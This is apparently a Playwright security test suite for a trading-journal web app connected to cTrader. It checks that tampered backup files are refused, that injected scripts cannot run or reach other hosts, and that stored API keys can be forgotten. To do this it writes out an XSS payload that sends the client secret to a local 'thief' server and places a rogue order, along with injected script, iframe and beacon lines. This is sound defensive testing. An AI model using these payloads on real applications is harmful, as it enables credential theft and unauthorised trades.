"""Sécurité (02/01/2027) : un fichier trafiqué n'entre pas, la page n'exécute que ses fichiers et ne parle qu'à cTrader, « Oublier » oublie. Fausses clés, faux cTrader, rien ne sort d'ici.
RACINE= python3 tests/securite.py = la version en service."""
from base import *
import http.server,threading
RAC=os.environ.get('RACINE','beta/'); R=[]; VOL=[]
def T(n,c,x=''): R.append(bool(c)); print(('OK   ' if c else 'ECHEC ')+n,'' if c else str(x)[:400])
class V(http.server.BaseHTTPRequestHandler): # le voleur : une autre adresse que l'appli
    def do_GET(s): VOL.append(s.path); s.send_response(200); s.send_header('Access-Control-Allow-Origin','*'); s.end_headers()
    def log_message(s,*a): pass
vs=http.server.ThreadingHTTPServer(('127.0.0.1',0),V); VP=vs.server_port; threading.Thread(target=vs.serve_forever,daemon=True).start()
RICHE=lire('donnees-riches.js'); X='"\'><xq></xq>'; PX='data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=='
# tous les écrans, chaque morceau de page étranger est noté
TOUR=r"""()=>{window.__hit=new Set();new MutationObserver(()=>document.querySelectorAll('xq').forEach(x=>{const e=x.closest('[id]');__hit.add((e?e.id:'?')+'/'+x.parentElement.className)})).observe(document,{childList:true,subtree:true});
 const w=ms=>new Promise(r=>setTimeout(r,ms)),t=f=>{try{f()}catch(e){}};
 window.__tour=async()=>{for(const g of ['home','prepare','journal','analyses','evolution','activation','backup']){t(()=>go(g));await w(40);if(g==='evolution')for(const b of document.querySelectorAll('#eTabs [data-etab]')){t(()=>b.click());await w(20)}if(g==='activation')for(const b of document.querySelectorAll('#actTabs [data-actv]')){t(()=>b.click());await w(20)}if(g==='journal')for(const k of ['live','done']){t(()=>jGo(k));await w(20)}}
  for(const x of [trades.find(isLiveT),trades.find(isClosed),trades.find(x=>!isExec(x))].filter(Boolean))for(const s of [0,'s1','s2','s3','s4']){t(()=>{go('journal');s?showT(x.id,false,'edit',s):showT(x.id)});await w(30)}
  if(analyses[0]){t(()=>{go('analyses');showA(analyses[0].id)});await w(40)}}}"""
def restaure(p,d,nom=f'/tmp/essais/secu-{os.getpid()}.json'): # le vrai geste : choisir le fichier, puis « Tout remplacer »
    json.dump(d,open(nom,'w')); p.evaluate("go('backup')"); p.wait_for_timeout(300); p.set_input_files('#import',nom); p.wait_for_timeout(500)
    if not p.locator('#confirmImportBtn').count(): return False
    p.evaluate("$('confirmImportBtn').click()"); p.wait_for_timeout(2200); return True
def ouvre(b): ctx,p,e=opened(b,'plein',root=RAC); p.evaluate("async()=>{await ctSave({cid:'F-CID',csec:'F-SEC',tok:'z',rtok:'F-REF'})}"); return ctx,p,e
with sync_playwright() as pw:
    b=pw.chromium.launch(executable_path='/usr/bin/google-chrome')
    # ---- 1. numéro de fiche trafiqué : vol de clé et ordre pirate
    ctx,p,e=ouvre(b); d=p.evaluate("backupData()"); js=f"fetch('http://127.0.0.1:{VP}/vol?'+CT.csec);ordC().then(c=>c.send(2106,{{comment:'PIRATE'}}))"; d['trades'][0]['id']='x"><img src=x onerror="'+js+'">'
    ok=restaure(p,d); tx=' '.join(p.locator('.toast').all_inner_texts()); p.evaluate("go('journal')"); p.wait_for_timeout(1000)
    T('numéro trafiqué : fichier refusé, et c’est dit',not ok and 'refusé' in tx,(ok,tx)); T('aucune clé envoyée',not VOL,VOL); T('aucun ordre pirate',not p.evaluate("__FK.log.filter(x=>x[0]===2106).length")); T('rien n’a changé',p.evaluate("trades.every(t=>!/</.test(t.id))")); ctx.close()
    # ---- 2. la deuxième barrière tient seule : du code glissé dans la page ne part pas
    ctx,p,e=ouvre(b); VOL.clear(); p.evaluate("""u=>{const d=document.createElement('div');document.body.appendChild(d);d.innerHTML='<img src=x onerror="window.__eu=1"><img src="'+u+'/img"><iframe src="'+u+'/cadre"></iframe>';const s=document.createElement('script');s.textContent='window.__eu=2';document.body.appendChild(s);const s2=document.createElement('script');s2.src=u+'/s.js';document.body.appendChild(s2);fetch(u+'/vol').catch(()=>0);navigator.sendBeacon(u+'/b','x')}""",f'http://127.0.0.1:{VP}'); p.wait_for_timeout(900)
    T('code glissé dans la page : pas exécuté',p.evaluate("window.__eu")is None,p.evaluate("window.__eu")); T('rien ne sort vers une autre adresse',not VOL,VOL); ctx.close()
    # ---- 3. un fichier ne choisit pas la fiche écrite : le compte cTrader reste le sien
    ctx,p,e=ouvre(b); a=p.evaluate("dbGet('meta','ctrader').then(c=>[c.cid,c.acc,!!c.live,!!c.ordLive])"); d=p.evaluate("backupData()"); d['drawings']={}; d['drawMeta']={'id':'ctrader','cid':'PIRATE','acc':'666','live':True,'ordLive':True}
    p.evaluate("d=>{validateBackup(d);return dbRestore(d)}",d); c=p.evaluate("dbGet('meta','ctrader').then(c=>[c.cid,c.acc,!!c.live,!!c.ordLive])"); T('compte cTrader intact',a==c,(a,c)); p.reload(); p.wait_for_timeout(1500); T('… et après réouverture',p.evaluate("[CT.cid,CT.acc,!!CT.live,!!CT.ordLive]")==a); ctx.close()
    # ---- 4. une vraie sauvegarde revient à l'identique, apostrophes, guillemets, « < » et photos compris
    ctx,p,e=ouvre(b); p.evaluate(RICHE); p.wait_for_timeout(700)
    p.evaluate("""async PX=>{const t=trades[0],a=analyses[0];await dbPut('trades',{...t,tNote:'J\\'ai dit "stop" & prix <24300, puis > 24 400 <3',images:[{id:crypto.randomUUID(),data:PX,orig:PX,name:'DAX H1',note:'l\\'entrée "ici"',phase:'entry'}]});await dbPut('analyses',{...a,uts:{H1:{trend:'up',note:'sous l\\'oblique',images:[]}}});await patchSettings({words:{own:[{id:'w1',t:'J\\'attends "mon" prix',w:'calm'}]}});await refresh()}""",PX)
    # photos automatiques mises de côté : l'appli peut en ajouter une pendant l'essai
    K="async()=>{const {exported,settings:s,...d}=await backupData();d.trades.forEach(t=>{t.images=(t.images||[]).filter(i=>i.name==='DAX H1');t.events=(t.events||[]).filter(x=>!/^Photo auto/.test(x.label||''));delete t.shots;delete t.updated});d.trades.sort((a,b)=>a.id<b.id?-1:1);d.analyses.sort((a,b)=>a.id<b.id?-1:1);return JSON.stringify([d,s.words,s.pv])}"
    d=p.evaluate("backupData()"); av=p.evaluate(K)
    if p.evaluate("typeof secData==='function'"): T('contrôle : rien de changé dans une vraie sauvegarde',p.evaluate("async()=>{const d=JSON.parse(JSON.stringify(await backupData()));return JSON.stringify(secData(d))===JSON.stringify(d)}"))
    T('vraie sauvegarde : acceptée',restaure(p,d)); ap=p.evaluate(K); T('… et tout revient à l’identique',av==ap,next((av[max(0,i-60):i+80]+' ≠ '+ap[max(0,i-60):i+80] for i in range(min(len(av),len(ap))) if av[i]!=ap[i]),''))
    t=p.evaluate("()=>{const d=JSON.parse('{\"trades\":[],\"n\":{\"id\":\"ctrader\",\"data\":\"'+'A'.repeat(10)+'\"}}');const L=Array.from({length:300},(_,i)=>({id:'f'+i,note:'x'.repeat(500),images:[{id:'i',data:'data:image/jpeg;base64,'+'A'.repeat(200000)}]}));d.trades=L;if(typeof secData!=='function')return 0;const q=performance.now();secData(d);return Math.round(performance.now()-q)}"); T('300 fiches avec photos : contrôlées en moins de 3 s',t<3000,t); print('     ',t,'ms'); ctx.close()
    # ---- 5. chaque champ trafiqué, un par un : rien d'étranger n'apparaît dans les écrans
    ctx,p,e=ouvre(b); p.evaluate(RICHE); p.wait_for_timeout(600); p.evaluate(TOUR); p.evaluate("async()=>{window.__b=JSON.stringify(await backupData())}")
    CAS={'images':"d.trades.forEach(t=>t.images=[{id:X,data:PX+X,orig:PX+X,phase:X,note:X,name:X,cv:{inst:X,ut:X}}]);d.analyses.forEach(a=>a.images=[{id:X,data:PX+X,note:X,name:X,cv:{inst:X,ut:X}}])",
     'lectures':"d.analyses.forEach(a=>{a.uts={H1:{trend:X,note:X,images:[{data:PX+X,id:'z'}]},[X]:{trend:'up',note:X}}});d.trades.forEach(t=>t.uts={H1:{trend:X,note:X}})",'phrases':"d.settings.words={own:[{id:X,t:X,w:X}]}",'états':"d.acts=[{id:X,date:new Date().toISOString(),level:X,urge:X,triggers:[X],note:X}]",
     'dates':"d.trades.forEach(t=>{if(t.snapshot)t.snapshot.fields.tDate=X})",'position':"d.trades.forEach(t=>{if(t.ct)t.ct.posId=X;else t.ct={posId:X,inst:X,at:X}})",'texte rangé':"d.trades.forEach(t=>t.tUts=JSON.stringify({H1:{trend:X,note:X}}).replace(/</g,'\\\\u003c'))",'tracés':"d.drawings={DAX:[{id:X,type:'txt',ut:'H1',a:{t:Date.now(),p:24300},s:X,nt:X,col:X}],[X]:[]}"}
    for k,c in CAS.items():
        h=p.evaluate("""async([X,PX])=>{const d=JSON.parse(__b);%s;__hit.clear();try{validateBackup(d)}catch(e){return ['refus']}await dbRestore(typeof secData==='function'?secData(d):d);await loadSettings();await refresh();await __tour();return [...__hit]}"""%c,[X,PX])
        T('champ trafiqué : '+k,h==[],h); p.evaluate("async()=>{await dbRestore(JSON.parse(__b));await loadSettings();await refresh()}")
    ctx.close()
    # ---- 6. les boutons qui avaient un onclick, et la photo avant / après
    ctx,p,e=ouvre(b); g=lambda:p.evaluate('curPage')
    p.evaluate("go('home')"); p.tap('#gearBtn'); p.wait_for_timeout(500); T('roue dentée : Réglages',g()=='backup',g())
    r=p.evaluate("""async()=>{const o={},w=()=>new Promise(r=>setTimeout(r,350));for(const k of ['reglages','accueil','fiche','regle']){go('journal');await w();const b=document.createElement('button');b.dataset.do=k;document.body.appendChild(b);b.click();await w();o[k]=curPage;b.remove()}return o}""") ; T('chaque bouton mène au bon écran',r=={'reglages':'backup','accueil':'home','fiche':'prepare','regle':'evolution'},r)
    r=p.evaluate("()=>{let n=0;const s=saveTrade;window.saveTrade=()=>{n++};document.querySelector('[data-do=enregistrer]')?.click();window.saveTrade=s;return n}"); T('« Enregistrer la fiche » : une seule fois',r==1,r)
    r=p.evaluate("()=>{const d=document.createElement('div');d.innerHTML='<input type=range data-cmpx min=0 max=100>';document.body.appendChild(d);const i=d.firstChild;i.value=30;i.dispatchEvent(new Event('input',{bubbles:true}));return d.style.getPropertyValue('--x')}"); T('curseur avant / après',r=='30%',r)
    T('aucune erreur, rien de bloqué à tort',not [x for x in e if 'favicon' not in x and '404' not in x],e[:3]); ctx.close()
    # ---- 7. oublier la clé
    ctx,p,e=ouvre(b); p.evaluate("()=>{localStorage.ctraderTest='{\"tok\":\"F\"}'}"); AU='tradingPilotageClean' if RAC else 'tradingPilotageBeta'
    p.evaluate("""n=>new Promise(r=>{const q=indexedDB.open(n,1);q.onupgradeneeded=()=>['trades','analyses','meta'].forEach(s=>q.result.createObjectStore(s,{keyPath:'id'}));q.onsuccess=()=>{const d=q.result,t=d.transaction('meta','readwrite');t.objectStore('meta').put({id:'ctrader',cid:'x',csec:'y',tok:'AUTRE',acc:'1',garde:1});t.oncomplete=()=>{d.close();r()}}})""",AU)
    p.reload(); p.wait_for_timeout(1800); T('clé laissée par la page d’essai : effacée',p.evaluate("localStorage.ctraderTest")is None)
    p.evaluate("async()=>{await keOther();await ordC();go('backup');setGo('ct',false);$('ctBox').dataset.edit='1';ctRender()}"); p.wait_for_timeout(500); x=p.inner_text('#ctBox'); T('l’autre version garde une clé : c’est écrit','garde aussi une clé' in x,x[:300]); p.locator('#ctBox').screenshot(path='secu-cle.png')
    T('depuis la bêta, la clé de la vraie appli ne s’efface pas',(p.locator('[data-sec-oth]').count()==0)==bool(RAC))
    if not RAC:
        p.locator('[data-sec-oth]').scroll_into_view_if_needed(); p.tap('[data-sec-oth]'); p.wait_for_timeout(200); T('un seul toucher : rien',p.evaluate("keOther()")is not None); p.tap('[data-sec-oth]'); p.wait_for_timeout(600); T('deux touchers : clé de la bêta effacée, le reste non',p.evaluate("keDb((d,end)=>{const q=d.transaction('meta').objectStore('meta').get('ctrader');q.onsuccess=()=>end([q.result.tok,q.result.csec,q.result.garde])})")==['','',1]); T('ici, rien n’a changé',p.evaluate('ctReady()'))
        p.evaluate("()=>{$('ctBox').dataset.edit='1';ctRender()}")
    p.evaluate("()=>{const b=document.querySelector('[data-ct-forget]');b.click();b.click()}"); p.wait_for_timeout(700); T('« Oublier » : plus de clé, plus de connexion ouverte',p.evaluate("[CT.tok,CT.csec,CT.rtok,!!OR.c,ordOn()]")==['','','',False,False],p.evaluate("[CT.tok,!!OR.c,ordOn()]")); ctx.close()
    # ---- 8. la page d'essai de l'API ne garde plus rien
    t=open(DEPOT+'/test-api.html',encoding='utf-8').read(); T('page d’essai : aucune clé gardée, aucun numéro','localStorage.setItem' not in t and not __import__('re').search(r'value="\d{5,}"',t))
    b.close()
print(sum(R),'/',len(R)); sys.exit(0 if all(R) else 1)
